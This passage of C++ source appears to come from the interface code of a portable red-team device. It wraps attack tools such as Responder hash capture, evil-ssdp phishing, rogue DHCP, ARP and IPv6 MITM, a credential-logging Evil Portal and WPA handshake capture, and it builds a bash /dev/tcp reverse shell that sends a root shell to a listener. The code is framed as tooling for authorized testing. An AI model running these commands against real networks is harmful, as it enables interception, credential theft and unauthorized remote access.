            if (ext != ".txt" && ext != ".csv") continue;
            names.push_back(de.path().filename().string());
        }
        std::sort(names.begin(), names.end());
        const std::string out_path = (fs::path(dir) / ("merged_" + timestamp_name() + ".csv")).string();
        std::ofstream out(out_path, std::ios::binary | std::ios::trunc);
        if (!out) return make_info(vm, assets, "Loot", "Export failed");
        out << "name,preview\n";
        for (const auto& n : names) {
            const std::string path = (fs::path(dir) / n).string();
            std::ifstream in(path);
            std::string first;
            if (in) std::getline(in, first);
            if (!first.empty() && first.back() == '\r') first.pop_back();
            const std::string prev = redact_line(i18n::clip(first, 48));
            out << '"' << n << "\",\"" << prev << "\"\n";
        }
        return make_info(vm, assets, "Loot", "Exported " + out_path);
    }
    if (st.name == "entry") {
        std::vector<MenuEntry> e;
        e.push_back(stage_entry(vm, id, tr("View"), "view", st.arg));
        e.push_back(stage_entry(vm, id, tr("Delete..."), "delconfirm", st.arg));
        return make_options(vm, assets, st.arg, std::move(e));
    }
    std::vector<std::string> names;
    std::error_code ec;
    for (const auto& de : fs::directory_iterator(dir, ec)) {
        std::error_code ec2;
        if (!de.is_regular_file(ec2)) continue;
        const auto ext = de.path().extension().string();
        if (ext != ".txt" && ext != ".csv") continue;
        if (safe_file_name(de.path().filename().string())) names.push_back(de.path().filename().string());
    }
    std::sort(names.begin(), names.end());
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Export merged CSV"), "export"));
    for (const auto& n : names) {
        std::ifstream in((fs::path(dir) / n).string());
        std::string first;
        if (in) std::getline(in, first);
        if (!first.empty() && first.back() == '\r') first.pop_back();
        const std::string label = n + ": " + i18n::clip(redact_line(first), 16);
        e.push_back(stage_entry(vm, id, label, "entry", n));
    }
    if (names.empty()) e.push_back({sfmt(tr("No .txt/.csv in %s"), dir.c_str()), [&vm]() { vm.go_back(); }});
    return make_options(vm, assets, tr("Loot Console"), std::move(e));
}

// Captured-network review. Parses every capture file (the Handshake and Kvxgotchi
// tools write .pcapng into ~/kvxputer/wifi/captures, and still scan the old /tmp
// folder) and lists one row per AP: SSID, BSSID, channel, and whether a handshake
// (EAPOL) was captured. Reuses the wardrive table so the rows expand to details.
Screen make_check_handshakes(VM& vm, AssetManager& assets, const Stage&) {
    // Read-only review of captured APs. The filter (Both / Handshakes / Networks)
    // is read by the worker, which re-emits the filtered rows when it changes; the
    // scan itself runs once. 0=Both (all), 1=Handshakes (got a handshake),
    // 2=Networks (beacon-only, no handshake yet).
    struct Shared {
        std::mutex mu;
        std::vector<screen::WardriveRow> all;
        int files = 0;
        bool scanned = false;
        std::atomic<int> filter{0};
        std::atomic<bool> dirty{true};
    };
    auto sh = std::make_shared<Shared>();
    static const char* const kFilterName[] = {N_("Both"), N_("Handshakes"), N_("Networks")};
    auto keep = [](int f, const screen::WardriveRow& r) {
        const bool hs = r.mark == "HANDSHAKE";
        return f == 0 || (f == 1 && hs) || (f == 2 && !hs);
    };

    auto worker = [sh, keep](Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
                             const screen::WardriveScreen::StatusFn& status) {
        status("scanning captures...");
        std::vector<std::string> roots = {tools::data_dir("wifi") + "/captures", "/tmp/kvxputerzero-captures"};
        const std::string cfg = captures_dir();
        if (cfg != roots[0] && cfg != roots[1]) roots.push_back(cfg);

        std::map<std::string, kvx::redteam::CapNetwork> nets;
        int files = 0;
        for (const auto& root : roots) {
            std::error_code ec;
            for (const auto& de : fs::recursive_directory_iterator(root, ec)) {
                if (cancel.load()) return;
                std::error_code e2;
                if (!de.is_regular_file(e2)) continue;
                const auto ext = lower(de.path().extension().string());
                if (ext != ".pcap" && ext != ".cap" && ext != ".pcapng") continue;
                kvx::redteam::scan_capture_file(de.path().string(), nets);
                if (++files >= 500) break;  // shortcut: bound work; raise if sessions grow
            }
        }

        std::vector<screen::WardriveRow> all;
        for (const auto& [bssid, n] : nets) {
            screen::WardriveRow row;
            row.key = bssid;
            row.name = n.ssid.empty() ? "(hidden)" : n.ssid;
            row.mac = bssid;
            row.radio = "wifi";
            if (n.channel > 0) row.channel = std::to_string(n.channel);
            row.mark = n.eapol > 0 ? "HANDSHAKE" : "beacon";
            row.details = {
                {"SSID", row.name},
                {"BSSID", bssid},
                {"Channel", n.channel > 0 ? std::to_string(n.channel) : "?"},
                {"Beacons", std::to_string(n.beacons)},
                {"EAPOL frames", std::to_string(n.eapol)},
            };
            all.push_back(std::move(row));
        }
        {
            std::lock_guard<std::mutex> lk(sh->mu);
            sh->all = std::move(all);
            sh->files = files;
            sh->scanned = true;
        }
        sh->dirty = true;

        // Emit the filtered view, then re-emit whenever the filter changes.
        while (!cancel.load()) {
            if (sh->dirty.exchange(false)) {
                const int f = sh->filter.load();
                std::vector<screen::WardriveRow> out;
                size_t total = 0;
                {
                    std::lock_guard<std::mutex> lk(sh->mu);
                    total = sh->all.size();
                    for (const auto& r : sh->all)
                        if (keep(f, r)) out.push_back(r);
                }
                const size_t shown = out.size();
                set_rows(std::move(out));
                if (total == 0)
                    status(sh->files == 0 ? "no capture files found"
                                          : sfmt("%d files, no networks", sh->files));
                else
                    status(sfmt("%s \u00b7 %d of %d", kFilterName[f], static_cast<int>(shown),
                                static_cast<int>(total)));
            }
            std::this_thread::sleep_for(std::chrono::milliseconds(100));
        }
    };

    auto set_filter = [sh](int f) {
        sh->filter = f;
        sh->dirty = true;
    };
    auto on_key = [set_filter](uint32_t key) -> bool {
        switch (key) {
        case 'b': case 'B': set_filter(0); return true;
        case 'h': case 'H': set_filter(1); return true;
        case 'n': case 'N': set_filter(2); return true;
        default: return false;
        }
    };

    auto scr = std::make_unique<screen::WardriveScreen>(vm, assets, tr("Captured Nets"), "SSID",
                                                        std::move(worker), on_key);
    scr->set_show_rssi(false);
    scr->set_column_headers("", "", tr("Handshake"));
    scr->set_tab_menu([sh, set_filter]() {
        const int cur = sh->filter.load();
        std::vector<view::widgets::ContextAction> acts;
        for (int f = 0; f < 3; ++f) {
            view::widgets::ContextAction a;
            a.label = tr(kFilterName[f]);
            a.active = (f == cur);
            a.on_select = [set_filter, f]() { set_filter(f); };
            acts.push_back(std::move(a));
        }
        return acts;
    });
    return scr;
}

Screen make_ntlm_clean(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NtlmClean;
    const std::string path = (fs::path(loot_dir()) / "ntlm.txt").string();
    if (st.name == "clean") {
        std::ifstream in(path);
        std::vector<std::string> lines;
        std::string l;
        while (in && std::getline(in, l)) {
            if (!l.empty() && l.back() == '\r') l.pop_back();
            l = trim(l);
            if (l.empty() || l[0] == '#') continue;
            lines.push_back(l);
        }
        std::set<std::string> uniq;
        std::vector<std::string> out;
        for (const auto& h : lines) {
            if (uniq.insert(h).second) out.push_back(h);
        }
        std::ofstream o(path, std::ios::binary | std::ios::trunc);
        if (!o) return make_info(vm, assets, "NTLM Clean", "Write failed");
        for (const auto& h : out) o << h << '\n';
        return make_info(vm, assets,
                         "NTLM Clean",
                         sfmt(tr("Kept %d unique\nDropped %d dups"), static_cast<int>(out.size()),
                              static_cast<int>(lines.size()) - static_cast<int>(out.size())));
    }
    if (st.name == "list") {
        std::ifstream in(path);
        std::vector<std::string> lines;
        std::string l;
        while (in && std::getline(in, l) && lines.size() < 100) {
            if (!l.empty() && l.back() == '\r') l.pop_back();
            l = trim(l);
            if (l.empty() || l[0] == '#') continue;
            lines.push_back(ntlm_mask_line(l));
        }
        if (lines.empty()) lines.push_back("No hashes in loot/ntlm.txt");
        return make_results(vm, assets, tr("NTLM hashes"), std::move(lines));
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("List (masked)"), "list"));
    e.push_back(stage_entry(vm, id, tr("Clean duplicates"), "clean"));
    return make_options(vm, assets, tr("NTLM Clean"), std::move(e));
}

Screen make_tv_b_gone(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::TvBGone;
    if (st.name == "run") {
        const bool eu = st.arg == "EU";
        return make_run(vm, assets, eu ? "TV-B-Gone EU" : "TV-B-Gone NA",
                        [eu](Cancel& cancel, const Log& log, const Status& status) {
                            const auto sender = platform::read_sender_info();
                            if (!sender.present) {
                                log(sender.error.empty() ? "IR unavailable" : sender.error);
                                return;
                            }
                            std::string err;
                            tools::tvbgone::run_blast(
                                eu ? tools::tvbgone::Region::EU : tools::tvbgone::Region::NA,
                                [&cancel]() { return cancel.load(); },
                                [&](size_t i, size_t total, const std::string& label) {
                                    status(sfmt("%s %zu/%zu", label.c_str(), i, total));
                                    if (i == 1 || (i % 5) == 0) log(sfmt("%s %zu/%zu", label.c_str(), i, total));
                                },
                                [&](const tools::tvbgone::PulseCode& code, std::string& e) {
                                    const auto r =
                                        platform::send_raw(code.pulses_us.data(), code.pulses_us.size(), code.carrier_hz);
                                    if (!r.ok) {
                                        e = r.error.empty() ? "IR unavailable" : r.error;
                                        return false;
                                    }
                                    return true;
                                },
                                err);
                            if (cancel) log("Stopped");
                            else if (!err.empty()) log(err);
                            else log("All codes sent");
                        });
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Region NA"), "run", "NA"));
    e.push_back(stage_entry(vm, id, tr("Region EU"), "run", "EU"));
    return make_options(vm, assets, "TV-B-Gone", std::move(e));
}

Screen make_tagtinker(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::TagTinker;
    auto plid_from_arg = [](const std::string& arg, uint8_t plid[4]) {
        std::memset(plid, 0, 4);
        if (arg.empty() || arg == "broadcast") return;
        tools::tagtinker::barcode_to_plid(arg.c_str(), plid);
    };
    if (st.name == "ask") {
        return make_prompt(vm, assets, "TagTinker", tr("17-digit barcode (empty=broadcast)"), "",
                           [&vm, id](const std::string& v) {
                               const std::string t = trim(v);
                               nav(vm, id, "menu", t.empty() ? "broadcast" : t);
                           });
    }
    if (st.name == "send") {
        // arg: action|plidkey
        const auto bar = st.arg.find('|');
        const std::string action = bar == std::string::npos ? st.arg : st.arg.substr(0, bar);
        const std::string key = bar == std::string::npos ? "broadcast" : st.arg.substr(bar + 1);
        return make_run(vm, assets, "TagTinker", [action, key, plid_from_arg](Cancel& cancel, const Log& log, const Status&) {
            (void)cancel;
            const auto sender = platform::read_sender_info();
            if (!sender.present) {
                log(sender.error.empty() ? "IR unavailable" : sender.error);
                return;
            }
            uint8_t plid[4]{};
            plid_from_arg(key, plid);
            uint8_t frame[tools::tagtinker::kMaxFrame];
            size_t n = 0;
            if (action == "ledon") {
                uint8_t ping[tools::tagtinker::kMaxFrame];
                const size_t pn = tools::tagtinker::make_ping(ping, sizeof(ping), plid);
                tools::tagtinker::PulseBurst pb;
                if (pn && tools::tagtinker::encode_pp4(ping, pn, pb)) {
                    (void)platform::send_raw(pb.pulses_us.data(), pb.pulses_us.size(), pb.carrier_hz);
                }
                n = tools::tagtinker::make_led(frame, sizeof(frame), plid, 0xC9, 5);
            } else if (action == "ledoff") {
                n = tools::tagtinker::make_led(frame, sizeof(frame), plid, 0x49, 1);
            } else if (action == "ping") {
                n = tools::tagtinker::make_ping(frame, sizeof(frame), plid);
            } else if (action == "refresh") {
                n = tools::tagtinker::make_refresh(frame, sizeof(frame), plid);
            } else if (action == "page") {
                n = tools::tagtinker::make_broadcast_page(frame, sizeof(frame), 0, false, 10);
            } else {
                log("unknown action");
                return;
            }
            if (n == 0) {
                log("frame build failed");
                return;
            }
            tools::tagtinker::PulseBurst pb;
            if (!tools::tagtinker::encode_pp4(frame, n, pb)) {
                log("PP4 encode failed");
                return;
            }
            const auto r = platform::send_raw(pb.pulses_us.data(), pb.pulses_us.size(), pb.carrier_hz);
            log(r.ok ? sfmt("Sent %s (%zu B)", action.c_str(), n) : ("Send failed: " + r.error));
        });
    }
    if (st.name == "menu") {
        const std::string key = st.arg.empty() ? "broadcast" : st.arg;
        std::vector<MenuEntry> e;
        e.push_back(stage_entry(vm, id, tr("LED ON"), "send", "ledon|" + key));
        e.push_back(stage_entry(vm, id, tr("LED OFF"), "send", "ledoff|" + key));
        e.push_back(stage_entry(vm, id, tr("Ping"), "send", "ping|" + key));
        e.push_back(stage_entry(vm, id, tr("Refresh"), "send", "refresh|" + key));
        e.push_back(stage_entry(vm, id, tr("Page flip (broadcast)"), "send", "page|" + key));
        e.push_back(stage_entry(vm, id, tr("Set barcode..."), "ask"));
        return make_options(vm, assets, "TagTinker ESL", std::move(e));
    }
    return make_tagtinker(vm, assets, Stage{"menu", "broadcast"});
}

Screen make_ir_carrier(VM& vm, AssetManager& assets) {
    return make_run(vm, assets, tr("IR Carrier"), [](Cancel& cancel, const Log& log, const Status& status) {
        status(N_("38 kHz, up to 8 s"));
        const auto r = platform::send_carrier(38000, 8000, cancel_ptr(cancel));
        if (cancel) log("Stopped");
        else if (!r.ok) log(r.error.empty() ? "IR unavailable" : r.error);
        else log("Done");
    });
}

std::string default_gateway_hint() {
    std::string err;
    const auto iface = platform::default_route_iface(err);
    return iface.gateway;
}

Screen make_smb_status(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::SmbStatus;
    if (st.name == "run") {
        const std::string host = trim(st.arg);
        return make_run(vm, assets, tr("SMB Status"), [host](Cancel& cancel, const Log& log, const Status&) {
            if (host.empty() || !valid_host(host)) {
                log("bad host");
                return;
            }
            if (cancel) return;
            const auto p139 = platform::tcp_probe(host, 139, 1000, false);
            const auto p445 = platform::tcp_probe(host, 445, 1000, false);
            log("Target " + host);
            log(sfmt("139/tcp %s", p139.open ? "open" : "closed"));
            log(sfmt("445/tcp %s", p445.open ? "open" : "closed"));
        });
    }
    return ask_then(vm, assets, id, tr("SMB Status"), tr("host IP"), default_gateway_hint(), "run");
}

// Per-tool help text for the ported attack/capture tools (shown by the H key / Help
// action on the RunScreen). Covers what it does, controls, an example where the tool
// takes input, and any required peripheral. Empty => no Help affordance.
std::string tool_help(ToolId id) {
    switch (id) {
    case ToolId::NetResponder:
        return "Responder\n\nPoisons LLMNR / NBT-NS / mDNS on the active network and captures "
               "NTLMv2 hashes.\n\nControls: runs automatically. Up/Down scroll, Esc stops.\n"
               "Hashes land in Responder's own logs dir.\nNeeds: root + the 'responder' tool.";
    case ToolId::NetReverseShell:
        return "Reverse Shell\n\nOpens a root shell back to your listener.\n\nFirst start a listener, "
               "e.g.  nc -lvnp 4444\nThen enter it as host:port (e.g. 10.0.0.5:4444).\n\nControls: "
               "Up/Down scroll, Esc closes the shell.\nNeeds: root.";
    case ToolId::NetEapSniff:
        return "EAP Identity Sniff\n\nPassively captures 802.1X EAPOL / EAP-Identity frames on the "
               "active interface. Read-only.\n\nControls: Up/Down scroll, Esc stops.\nNeeds: root + "
               "tcpdump.";
    case ToolId::NetSsdpPoison:
        return "SSDP Poisoner\n\nAnswers SSDP/UPnP discovery with a spoofed device to lure clients to "
               "a fake service page.\n\nControls: runs automatically. Esc stops.\nNeeds: root + "
               "evil-ssdp.";
    case ToolId::NetSmbEnum:
        return "SMB Enum\n\nEnumerates SMB shares, users and policy on a host.\n\nExample target: "
               "192.168.1.10\n\nControls: Up/Down scroll, Esc stops.\nNeeds: root + enum4linux-ng or "
               "smbclient.";
    case ToolId::NetSwitchDns:
        return "Switch DNS\n\nPoints this device's DNS resolver at a server you choose.\n\nExample: "
               "1.1.1.1\n\nControls: Esc back.\nNeeds: root.";
    case ToolId::NetRogueDhcp:
        return "Rogue DHCP\n\nRaces the real DHCP server to hand clients a gateway/DNS you choose "
               "(redirect / MITM). The lease range is taken from this interface's /24.\n\nEnter the "
               "gateway+DNS IP to advertise (usually your own IP).\n\nControls: Up/Down scroll, Esc "
               "stops.\nNeeds: root + dnsmasq.";
    case ToolId::NetIpv6RaMitm:
        return "IPv6-RA MITM\n\nAdvertises this host as the default IPv6 router (SLAAC) so IPv6 "
               "traffic routes through you. This is the 'become the router' variant, not a flood.\n\n"
               "Enter an IPv6 prefix, e.g. 2001:db8:1::/64.\n\nControls: Esc stops.\nNeeds: root + "
               "fake_router6 (thc-ipv6).";
    case ToolId::NetArpMitm:
        return "Network Hijack\n\nARP-MITM a victim and the gateway (intercept, not cut) with IP "
               "forwarding on.\n\nEnter the victim IP (e.g. 192.168.1.20).\n\nControls: Esc stops and "
               "restores ARP.\nNeeds: root + arpspoof (dsniff).";
    case ToolId::NetReverseTunnel:
        return "Reverse Tunnel\n\nExposes a device-local port on a remote host via ssh -R.\n\nFormat: "
               "user@host rport lport  (e.g. me@1.2.3.4 8022 22).\n\nControls: Esc closes the tunnel.\n"
               "Needs: root + an SSH key for the remote (key auth only).";
    case ToolId::WifiChangeMac:
        return "Change MAC\n\nSets the active interface MAC.\n\nType 'random' or a MAC like "
               "02:11:22:33:44:55.\n\nControls: Esc back.\nNeeds: root.";
    case ToolId::WifiSniffer:
        return "Sniffer\n\nCapture: live packet log (tcpdump). With a monitor adapter it captures "
               "802.11; otherwise the active interface. Esc stops, then you can save the log.\n\n"
               "View: open saved captures on this device (~/kvxputer/captures).\n\n"
               "Controls: Up/Down scroll, Esc stops/back.\nNeeds: root + tcpdump for Capture. "
               "A USB monitor adapter for 802.11.";
    case ToolId::WifiHandshake:
        return "Handshake / PMKID\n\nCaptures WPA handshakes and PMKIDs (hashcat 22000) with "
               "hcxdumptool. No deauth.\n\nSaved to ~/kvxputer/wifi/captures.\n\nControls: Esc stops.\n"
               "Needs: root + hcxdumptool + a USB monitor adapter (required).";
    case ToolId::WifiEvilPortal:
        return "Evil Portal\n\nRogue open AP + captive page served to clients; posted form fields are "
               "logged.\n\nFirst pick the frontend: the built-in page, or your own .html dropped in the "
               "portals folder (~/kvxputer/portals). Then enter an SSID (letters/digits/"
               "space/-_. , max 32). Logged to /tmp/kvxputerzero-evilportal/creds.log.\n\n"
               "Controls: Esc tears it all down.\nNeeds: root + hostapd/dnsmasq/python3 + an AP-capable "
               "adapter.";
    case ToolId::WifiPassRecovery:
        return "WiFi Pass Recovery\n\nLists this device's saved Wi-Fi networks and their PSKs "
               "(NetworkManager).\n\nControls: Up/Down scroll, Esc back.\nNeeds: root.";
    case ToolId::WifiProbes:
        return "Probes\n\nPassively captures 802.11 probe requests (devices searching for SSIDs).\n\n"
               "Controls: Up/Down scroll, Esc stops.\nNeeds: root + tcpdump + a USB monitor adapter "
               "(required).";
    case ToolId::WifiKvxgotchi:
        return "Kvxgotchi\n\nPwnagotchi-style passive WPA harvester. The face and count update as "
               "handshakes/PMKIDs land.\n\nSaved to ~/kvxputer/wifi/captures.\n\nControls: Esc stops.\n"
               "Needs: root + hcxdumptool + a USB monitor adapter (required).";
    case ToolId::BleIBeacon:
        return "iBeacon\n\nAdvertises an Apple iBeacon frame (sample UUID) from the controller.\n\n"
               "Controls: Esc stops advertising.\nNeeds: root + btmgmt (bluez).";
    case ToolId::GpsMap:
        if (ui::kLarge)
            return "Offline Map\n\nMap from Protomaps vector tiles.\n\n"
                   "Arrows/WASD or drag pan  +/- wheel or pinch zoom  double-tap zoom in\n"
                   "P places  G GPS  N go to  M measure  L layers  Enter select point\n"
                   "Tab menu: search, save place here, map packs, track.\n\n"
                   "Map packs lists continents/countries — Enter downloads that region (not the planet).\n"
                   "Attribution: © OpenStreetMap © Protomaps.";
        return "Offline Map\n\nKeyboard map from Protomaps vector tiles.\n\n"
               "F/X/Z/C pan  5/7 zoom  6 follow  S save place  D maps  P places  G GPS\n"
               "N go to  M measure  L layers  W wardrive  Enter select point  Tab menu\n\n"
               "D lists continents/countries — Enter downloads that region (not the planet).\n"
               "Attribution: © OpenStreetMap © Protomaps.";
    case ToolId::InstallTools:
        return "Install Tools\n\nInstalls the Linux tools the red-team apps wrap, so you "
               "don't have to SSH in.\n\n'Check status' lists which are present. 'Install all' "
               "installs the Debian packages, then fetches responder and enum4linux-ng from GitHub "
               "(those two are not in Debian apt). Needs internet + the admin password.\n\n"
               "evil-ssdp is not included.";
    case ToolId::UhfScan:
        return "UHF Scan\n\nInventory EPC Class1 Gen2 tags on Unit UHF-RFID.\n\n"
               "S single  C start/stop  P pause  O reorder once  X clear  V save CSV  B beep\n"
               "Tab = GPS (reconnect / satellites / blank)  Esc = save or discard\n"
               "Rows stay in first-seen order; ~cm is a rough RSSI estimate (not a tape).\n"
               "6 open tag  4 back\n\nNeeds: Unit on Grove UART /dev/serial0 @ 115200, dialout.\n"
               "GPS: Cap LoRa / gpsd work alongside UHF; Unit GPS shares Grove UART so it conflicts.";
    case ToolId::UhfLocate:
        return "UHF Locate\n\nGeiger-style find for one EPC. Stronger/weaker, not distance.\n\n"
               "Esc stops. Power step-down is optional in Settings.";
    case ToolId::UhfWrite:
        return "UHF Write\n\nWrites one selected tag only. Refuses if 0 or 2+ tags respond.\n"
               "Verify after write. Own/authorized tags only.";
    case ToolId::UhfLockKill:
        return "UHF Lock / Kill\n\nIrreversible. Needs Advanced in Settings, single tag, type LOCK or KILL.";
    case ToolId::UhfSettings:
        return "UHF Settings\n\nRegion (required first run), TX power 18–26 dBm, hopping, Q/session.";
    default:
        return "";
    }
}

// Missing red-team binary: offer that package and Install all. Empty when every bin is present.
Screen offer_if_missing(VM& vm, AssetManager& assets, const std::string& title,
                        std::initializer_list<const char*> bins) {
    std::vector<MenuEntry> e;
    for (const char* b : bins) {
        if (!which_bin(b).empty()) continue;
        const auto* d = kvx::redteam::find_bin(b);
        if (!d) continue;
        e.push_back(stage_entry(vm, ToolId::InstallTools, sfmt(tr("Install %s"), d->label), "install", d->id));
    }
    if (e.empty()) return {};
    e.push_back(stage_entry(vm, ToolId::InstallTools, tr("Install all"), "install"));
    return make_options(vm, assets, title, std::move(e));
}

// Install Tools: guided installer for the Linux tools the red-team apps wrap, so the user
// never has to SSH in. "Check status" lists what's present; "Install all" runs as root.
Screen make_install_tools(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::InstallTools;
    if (st.name == "status") {
        return make_run(vm, assets, tr("Tool status"), [](Cancel&, const Log& log, const Status& status) {
            int missing = 0;
            for (const auto& d : kvx::redteam::kDeps) {
                const bool have = !which_bin(d.bin).empty();
                if (!have) ++missing;
                log(std::string(have ? "[ok] " : "[--] ") + d.label);
            }
            log("");
            log("evil-ssdp (SSDP Poisoner): not in apt - install separately.");
            status(missing == 0 ? "all installed" : sfmt("%d missing - use Install all", missing));
        });
    }
    if (st.name == "install") {
        if (which_bin("apt-get").empty())
            return make_info(vm, assets, tr("Install Tools"),
                             "apt-get was not found. This device is not Debian/apt-based; install the "
                             "tools with your own package manager.");
        const std::string which = trim(st.arg);
        if (!which.empty() && !kvx::redteam::find_id(which))
            return make_info(vm, assets, tr("Install Tools"), "Unknown tool.");
        const std::string param = which.empty() ? "install" : ("install:" + which);
        if (Screen need = require_root_session(vm, assets, id, param); need) return need;
        const auto* dep = which.empty() ? nullptr : kvx::redteam::find_id(which);
        const std::string title = dep ? sfmt(tr("Install %s"), dep->label) : std::string(tr("Install all"));
        return make_run(vm, assets, title,
                        root_stream_worker(title, {"/bin/bash", "-c", kvx::redteam::install_cmd(which)}),
                        tool_help(id));
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Check status"), "status"));
    e.push_back(stage_entry(vm, id, tr("Install all"), "install"));
    return make_options(vm, assets, tr("Red-team tools setup"), std::move(e));
}

// Responder: LLMNR / NBT-NS / mDNS poisoning + NTLMv2 capture. Wraps the installed
// `responder` tool, run as root, streamed live. Covers the ADV NTLMv2 / WPAD /
// mDNS-poison family (they are the same tool's roles).
Screen make_responder(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetResponder;
    if (Screen ask = confirm_start(vm, id, assets, tr("Responder"), st); ask) return ask;
    if (Screen miss = offer_if_missing(vm, assets, tr("Responder"), {"responder"})) return miss;
    if (Screen need = require_root_session(vm, assets, id, st.name); need) return need;
    const std::string bin = which_bin("responder");
    std::string err;
    const auto ifc = platform::default_route_iface(err);
    if (ifc.name.empty())
        return make_info(vm, assets, tr("Responder"),
                         "No active network interface" + (err.empty() ? std::string() : ": " + err));
    return make_run(vm, assets, tr("Responder"),
                    root_stream_worker("responder on " + ifc.name, {bin, "-I", ifc.name, "-wv"}), tool_help(id));
}

// Reverse Shell: connect-back root shell to a listener (host:port), using bash's
// /dev/tcp so no extra tool is needed. Pivot/C2 for authorized engagements.
Screen make_reverse_shell(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetReverseShell;
    if (st.name == "run") {
        std::string host;
        uint16_t port = 0;
        if (!split_host_port(trim(st.arg), host, port, 0) || port == 0 || !valid_host(host))
            return make_info(vm, assets, tr("Reverse Shell"), "Enter a listener as host:port (e.g. 10.0.0.5:4444).");
        if (Screen need = require_root_session(vm, assets, id, "run:" + st.arg); need) return need;
        const std::string tgt = host + ":" + std::to_string(port);
        // The inner shell's I/O goes to the socket, so nothing streams here; say so.
        const std::string cmd = "echo 'dialed " + tgt +
                                " - shell I/O is on your listener; Esc closes'; "
                                "bash -i >& /dev/tcp/" + host + "/" + std::to_string(port) + " 0>&1";
        return make_run(vm, assets, tr("Reverse Shell"),
                        root_stream_worker("reverse shell -> " + tgt, {"/bin/bash", "-c", cmd}), tool_help(id));
    }
    return ask_then(vm, assets, id, tr("Reverse Shell"), "listener host:port (e.g. 10.0.0.5:4444)", "", "run");
}

// EAP Identity Sniff: passive capture of 802.1X EAPOL frames on the active iface
// (wraps tcpdump). Read-only; no transmit.
Screen make_eap_sniff(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetEapSniff;
    if (Screen ask = confirm_start(vm, id, assets, tr("EAP Sniff"), st); ask) return ask;
    if (Screen miss = offer_if_missing(vm, assets, tr("EAP Sniff"), {"tcpdump"})) return miss;
    if (Screen need = require_root_session(vm, assets, id, st.name); need) return need;
    const std::string bin = which_bin("tcpdump");
    std::string err;
    const auto ifc = platform::default_route_iface(err);
    if (ifc.name.empty())
        return make_info(vm, assets, tr("EAP Sniff"),
                         "No active network interface" + (err.empty() ? std::string() : ": " + err));
    return make_run(vm, assets, tr("EAP Sniff"),
                    root_stream_worker("sniffing EAPOL on " + ifc.name,
                                       {bin, "-l", "-n", "-A", "-i", ifc.name, "ether proto 0x888e"}), tool_help(id));
}

// SSDP Poisoner: answer SSDP/UPnP discovery with a spoofed device to lure clients
// to a fake service page (credential capture). Wraps evil-ssdp.
Screen make_ssdp_poison(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetSsdpPoison;
    if (Screen ask = confirm_start(vm, id, assets, tr("SSDP Poisoner"), st); ask) return ask;
    if (Screen need = require_root_session(vm, assets, id, st.name); need) return need;
    const std::string bin = which_bin("evil-ssdp");
    if (bin.empty())
        return make_info(vm, assets, tr("SSDP Poisoner"),
                         "evil-ssdp is not installed.\n\nIt is not in Debian apt, so Install Tools "
                         "cannot fetch it. Install it from the evil-ssdp project.");
    std::string err;
    const auto ifc = platform::default_route_iface(err);
    if (ifc.name.empty())
        return make_info(vm, assets, tr("SSDP Poisoner"),
                         "No active network interface" + (err.empty() ? std::string() : ": " + err));
    // evil-ssdp serves its phishing page from a bundled template; without -t newer
    // versions error out. "microsoft-azure" is one of its shipped sets.
    return make_run(vm, assets, tr("SSDP Poisoner"),
                    root_stream_worker("evil-ssdp on " + ifc.name,
                                       {bin, "-t", "microsoft-azure", ifc.name}),
                    tool_help(id));
}

// SMB Enum: shares / users / policy recon on a host (enum4linux if present, else
// smbclient -L + nmblookup). Read-only enumeration; runs as the current user.
Screen make_smb_enum(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetSmbEnum;
    if (which_bin("enum4linux-ng").empty() && which_bin("enum4linux").empty() && which_bin("smbclient").empty()) {
        if (Screen miss = offer_if_missing(vm, assets, tr("SMB Enum"), {"enum4linux-ng", "smbclient"})) return miss;
    }
    if (st.name == "run") {
        const std::string host = trim(st.arg);
        if (host.empty() || !valid_host(host))
            return make_info(vm, assets, tr("SMB Enum"), "Enter a host IP or name (e.g. 192.168.1.10).");
        // Stream the output so a slow enum4linux fills the log live and Esc cancels,
        // instead of a blank screen for up to a minute. Runs under the elevated session.
        if (Screen need = require_root_session(vm, assets, id, "run:" + st.arg); need) return need;
        const std::string cmd =
            "if command -v enum4linux-ng >/dev/null 2>&1; then timeout 60 enum4linux-ng -A " + host + "; "
            "elif command -v enum4linux >/dev/null 2>&1; then timeout 60 enum4linux -a " + host + "; "
            "elif command -v smbclient >/dev/null 2>&1; then echo '== shares (smbclient -L) =='; "
            "timeout 20 smbclient -L //" + host + " -N; "
            "command -v nmblookup >/dev/null 2>&1 && { echo; echo '== names (nmblookup -A) =='; "
            "timeout 15 nmblookup -A " + host + "; }; "
            "else echo 'install smbclient or enum4linux-ng'; fi";
        return make_run(vm, assets, tr("SMB Enum"),
                        root_stream_worker("enumerating " + host, {"/bin/bash", "-c", cmd}), tool_help(id));
    }
    return ask_then(vm, assets, id, tr("SMB Enum"), tr("host IP"), default_gateway_hint(), "run");
}

// Switch DNS: point the device resolver at a chosen DNS server (writes
// /etc/resolv.conf). Redirect/MITM helper; shows the resulting file.
Screen make_switch_dns(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetSwitchDns;
    if (st.name == "run") {
        const std::string dns = trim(st.arg);
        if (dns.empty() || !valid_host(dns)) return make_info(vm, assets, tr("Switch DNS"), "Enter a DNS server IP.");
        if (Screen need = require_root_session(vm, assets, id, "run:" + st.arg); need) return need;
        const std::string cmd =
            "printf 'nameserver %s\\n' " + dns + " > /etc/resolv.conf && echo 'set resolv.conf:' && cat /etc/resolv.conf";
        return make_run(vm, assets, tr("Switch DNS"), root_stream_worker("setting DNS " + dns, {"/bin/sh", "-c", cmd}), tool_help(id));
    }
    return ask_then(vm, assets, id, tr("Switch DNS"), tr("DNS server IP"), "", "run");
}

